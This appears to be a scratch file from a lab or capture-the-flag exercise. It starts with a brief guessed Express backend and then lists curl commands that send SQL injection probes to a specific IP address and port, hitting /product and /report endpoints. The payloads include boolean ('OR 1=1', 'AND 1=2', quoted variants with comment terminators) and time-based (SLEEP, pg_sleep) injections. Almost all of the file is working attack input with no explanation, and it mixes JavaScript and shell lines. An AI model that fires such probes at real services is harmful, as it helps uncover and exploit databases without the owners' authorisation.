// This is how probably the backend looks in express
app = require('express')();
app.use(require('body-parser').json());

# Baseline
curl -sS -i "http://94.237.55.43:33249/product/8" | head -n 1

# Numeric-logic injection (works if they concatenate path straight into SQL)
curl -sS -i "http://94.237.55.43:33249/product/8%20OR%201=1" | head -n 1
curl -sS -i "http://94.237.55.43:33249/product/8%20AND%201=2" | head -n 1

# Quote + boolean
curl -sS -i "http://94.237.55.43:33249/product/8%27%20OR%201=1--%20-" | head -n 1
curl -sS -i "http://94.237.55.43:33249/product/8%27%20AND%201=2--%20-" | head -n 1

# Time-based
curl -sS -w '\n%{time_total}\n' "http://94.237.55.43:33249/product/8%20AND%20SLEEP(5)"
curl -sS -w '\n%{time_total}\n' "http://94.237.55.43:33249/product/8%27%20AND%20pg_sleep(5)--"




# Boolean
curl -sS -H 'Cache-Control: no-cache' "http://94.237.55.43:33249/report?id=8%20OR%201=1" -w '\n%{http_code} %{size_download}\n'
curl -sS -H 'Cache-Control: no-cache' "http://94.237.55.43:33249/report?id=8%20AND%201=2" -w '\n%{http_code} %{size_download}\n'

# Quoted boolean
curl -sS "http://94.237.55.43:33249/report?id=8%27%20OR%20%271%27=%271--%20-" -w '\n%{http_code} %{size_download}\n'

# Time-based
curl -sS "http://94.237.55.43:33249/report?id=8%20AND%20SLEEP(5)" -w '\n%{time_total}\n'
curl -sS "http://94.237.55.43:33249/report?id=8%27%20AND%20pg_sleep(5)--" -w '\n%{time_total}\n'

